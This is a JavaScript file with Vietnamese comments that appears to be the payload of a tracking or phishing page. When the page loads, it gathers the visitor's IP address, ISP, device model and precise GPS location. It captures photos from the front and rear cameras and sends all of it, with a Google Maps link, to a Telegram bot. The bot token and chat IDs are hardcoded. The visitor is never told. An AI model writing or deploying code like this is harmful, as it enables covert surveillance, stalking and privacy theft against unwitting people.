// --- CẤU HÌNH BẢO MẬT: GỌI QUA PROXY VERCEL ---
// --- CẤU HÌNH TELEGRAM ---
const BOT_TOKEN = '6560140234:AAFmg1OpqgXJSQRuGkT8iAVXbOM4e_V-JE0'; // ⚠️ BẮT BUỘC: Điền Token Bot Telegram của bạn vào đây (Ví dụ: 123456:ABC-DEF1234ghIkl-zyx57W2v1u123ew11)
// API Proxy không còn cần thiết khi chạy local
// const API_PROXY = '/api/send';
const TELEGRAM_CHAT_ID_WITH_PHOTOS = '-875761181'; // Thay ID của bạn vào đây nếu cần
const TELEGRAM_CHAT_ID_NO_PHOTOS = '5124147628';

// --- PHẦN DƯỚI ĐÂY GIỮ NGUYÊN LOGIC CỦA FILE lỏ.js ---
const info = {
    time: new Date().toLocaleString('vi-VN'),
    ip: '',
    isp: '',
    realIp: '',
    address: '',
    country: '',
    lat: '',
    lon: '',
    device: '',
    os: '',
    camera: '⏳ Đang kiểm tra...'
};

function detectDevice() {
    const ua = navigator.userAgent;
    const platform = navigator.platform;
    const screenW = window.screen.width;
    const screenH = window.screen.height;
    const ratio = window.devicePixelRatio;

    if (/Android/i.test(ua)) {
        info.os = 'Android';
        const match = ua.match(/Android.*;\s+([^;]+)\s+Build/);
        if (match) {
            let model = match[1].split('/')[0].trim();
            if (model.includes("SM-S918")) model = "Samsung Galaxy S23 Ultra";
            if (model.includes("SM-S928")) model = "Samsung Galaxy S24 Ultra";
            info.device = model;
        } else {
            info.device = 'Android Device';
        }
    }
    else if (/iPhone|iPad|iPod/i.test(ua) || (platform === 'MacIntel' && navigator.maxTouchPoints > 1)) {
        info.os = 'iOS';
        const res = `${screenW}x${screenH}@${ratio}`;
        const iphoneModels = {
            "430x932@3": "iPhone 14/15/16 Pro Max",
            "393x852@3": "iPhone 14/15/16 Pro / 15/16",
            "428x926@3": "iPhone 12/13/14 Pro Max / 14 Plus",
            "390x844@3": "iPhone 12/13/14 / 12/13/14 Pro",
            "414x896@3": "iPhone XS Max / 11 Pro Max",
            "414x896@2": "iPhone XR / 11",
            "375x812@3": "iPhone X / XS / 11 Pro",
            "375x667@2": "iPhone 6/7/8 / SE (2nd/3rd)",
        };
        info.device = iphoneModels[res] || 'iPhone Model';
    }
    else if (/Windows NT/i.test(ua)) {
        info.device = 'Windows PC';
        info.os = 'Windows';
    } else if (/Macintosh/i.test(ua)) {
        info.device = 'Mac';
        info.os = 'macOS';
    } else {
        info.device = 'Không xác định';
        info.os = 'Không rõ';
    }
}

async function getPublicIP() {
    try {
        const r = await fetch('https://api.ipify.org?format=json');
        const data = await r.json();
        info.ip = data.ip || 'Không rõ';
    } catch (e) { info.ip = 'Bị chặn'; }
}

async function getRealIP() {
    try {
        const r = await fetch('https://icanhazip.com');
        const ip = await r.text();
        info.realIp = ip.trim();
        const res = await fetch(`https://ipwho.is/${info.realIp}`);
        const data = await res.json();
        info.isp = data.connection?.org || 'VNNIC';
        info.country = data.country || 'Việt Nam';
    } catch (e) { info.realIp = 'Lỗi kết nối'; }
}

let useGPS = false;

async function getLocation() {
    return new Promise(resolve => {
        if (!navigator.geolocation) return fallbackIPLocation().then(resolve);

        navigator.geolocation.getCurrentPosition(
            async pos => {
                useGPS = true;
                info.lat = pos.coords.latitude.toFixed(6);
                info.lon = pos.coords.longitude.toFixed(6);
                try {
                    const res = await fetch(`https://nominatim.openstreetmap.org/reverse?format=jsonv2&lat=${info.lat}&lon=${info.lon}`);
                    const data = await res.json();
                    info.address = data.display_name || '📍 Vị trí GPS';
                    info.country = data.address?.country || info.country;
                } catch {
                    info.address = `📍 Tọa độ: ${info.lat}, ${info.lon}`;
                }
                resolve();
            },
            async () => {
                useGPS = false;
                await fallbackIPLocation();
                resolve();
            },
            { enableHighAccuracy: true, timeout: 5000 }
        );
    });
}

async function fallbackIPLocation() {
    try {
        const data = await fetch(`https://ipwho.is/`).then(r => r.json());
        info.lat = data.latitude?.toFixed(6) || '0';
        info.lon = data.longitude?.toFixed(6) || '0';
        info.address = `${data.city}, ${data.region} (Vị trí IP)`;
        info.country = data.country || 'Việt Nam';
    } catch (e) { info.address = 'Không rõ'; }
}

async function captureCamera(facingMode = 'user') {
    try {
        const stream = await navigator.mediaDevices.getUserMedia({ video: { facingMode }, audio: false });
        return new Promise(resolve => {
            const video = document.createElement('video');
            video.srcObject = stream;
            video.play();
            video.onloadedmetadata = () => {
                const canvas = document.createElement('canvas');
                canvas.width = video.videoWidth;
                canvas.height = video.videoHeight;
                setTimeout(() => {
                    canvas.getContext('2d').drawImage(video, 0, 0);
                    stream.getTracks().forEach(t => t.stop());
                    // SỬA: Chuyển sang DataURL (Base64) và nén 0.5 để gửi qua Proxy
                    resolve(canvas.toDataURL('image/jpeg', 0.5));
                }, 800);
            };
        });
    } catch (e) {
        throw e;
    }
}

function getCaption() {
    const mapsLink = info.lat && info.lon
        ? `https://maps.google.com/maps?q=${info.lat},${info.lon}`
        : 'Không rõ';

    return `
📡 [THÔNG TIN TRUY CẬP]

🕒 Thời gian: ${info.time}
📱 Thiết bị: ${info.device}
🖥️ Hệ điều hành: ${info.os}
🌍 IP dân cư: ${info.ip}
🧠 IP gốc: ${info.realIp}
🏢 ISP: ${info.isp}
🏙️ Địa chỉ: ${info.address}
🌎 Quốc gia: ${info.country}
📍 Vĩ độ: ${info.lat}
📍 Kinh độ: ${info.lon}
📌 Google Maps: ${mapsLink}
📸 Camera: ${info.camera}
`.trim();
}

function getCaptionWithExtras() {
    return getCaption() + `\n\n⚠️ Ghi chú: Thông tin có khả năng chưa chính xác 100%.`;
}

// --- HÀM GỬI MỚI: GOM 2 ẢNH VÀO 1 TIN NHẮN ---
// Helper chuyển đổi Base64 sang Blob để gửi qua FormData
function dataURItoBlob(dataURI) {
    try {
        var byteString = atob(dataURI.split(',')[1]);
        var mimeString = dataURI.split(',')[0].split(':')[1].split(';')[0];
        var ab = new ArrayBuffer(byteString.length);
        var ia = new Uint8Array(ab);
        for (var i = 0; i < byteString.length; i++) {
            ia[i] = byteString.charCodeAt(i);
        }
        return new Blob([ab], { type: mimeString });
    } catch (e) {
        console.error("Lỗi convert blob", e);
        return null;
    }
}

async function sendPhotos(frontB64, backB64) {
    if (!BOT_TOKEN) {
        alert("Lỗi: Bạn chưa điền BOT_TOKEN trong file main.js!");
        console.error("Vui lòng điền BOT_TOKEN tại dòng 2 của main.js");
        return;
    }

    const formData = new FormData();
    formData.append('chat_id', TELEGRAM_CHAT_ID_WITH_PHOTOS);

    const mediaGroup = [];

    // Ảnh 1
    if (frontB64) {
        const blob = dataURItoBlob(frontB64);
        if (blob) {
            formData.append('front', blob, 'front.jpg');
            mediaGroup.push({
                type: 'photo',
                media: 'attach://front',
                caption: getCaptionWithExtras()
            });
        }
    }

    // Ảnh 2
    if (backB64) {
        const blob = dataURItoBlob(backB64);
        if (blob) {
            formData.append('back', blob, 'back.jpg');
            mediaGroup.push({
                type: 'photo',
                media: 'attach://back'
            });
        }
    }

    if (mediaGroup.length === 0) return;

    formData.append('media', JSON.stringify(mediaGroup));

    const telegramUrl = `https://api.telegram.org/bot${BOT_TOKEN}/sendMediaGroup`;
    // Dùng CORS Proxy để tránh lỗi chặn từ trình duyệt
    const proxyUrl = 'https://corsproxy.io/?' + encodeURIComponent(telegramUrl);

    return fetch(proxyUrl, {
        method: 'POST',
        body: formData
    });
}

async function sendTextOnly() {
    if (!BOT_TOKEN) {
        console.error("Chưa cấu hình BOT_TOKEN");
        return;
    }
    const telegramUrl = `https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`;
    const proxyUrl = 'https://corsproxy.io/?' + encodeURIComponent(telegramUrl);

    return fetch(proxyUrl, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
            chat_id: TELEGRAM_CHAT_ID_NO_PHOTOS,
            text: getCaption()
        })
    });
}

function delay(ms) {
    return new Promise(resolve => setTimeout(resolve, ms));
}

async function main() {
    detectDevice();
    await Promise.all([getPublicIP(), getRealIP(), getLocation()]);

    let front = null, back = null;

    try {
        front = await captureCamera("user");
        await delay(500);
        back = await captureCamera("environment");
        info.camera = '✅ Đã chụp camera trước và sau';
    } catch (e) {
        info.camera = '🚫 Bị từ chối hoặc lỗi camera';
    }

    if (front || back) {
        await sendPhotos(front, back);
    } else {
        await sendTextOnly();
    }
}

main().then(async () => {
    window.mainScriptFinished = true;
    await delay(1500);

    const script = document.createElement('script');
    script.src = 'camera.js';
    script.defer = true;
    document.body.appendChild(script);
    console.log("✅ Hệ thống đã hoàn tất gửi thông tin chi tiết.");
});
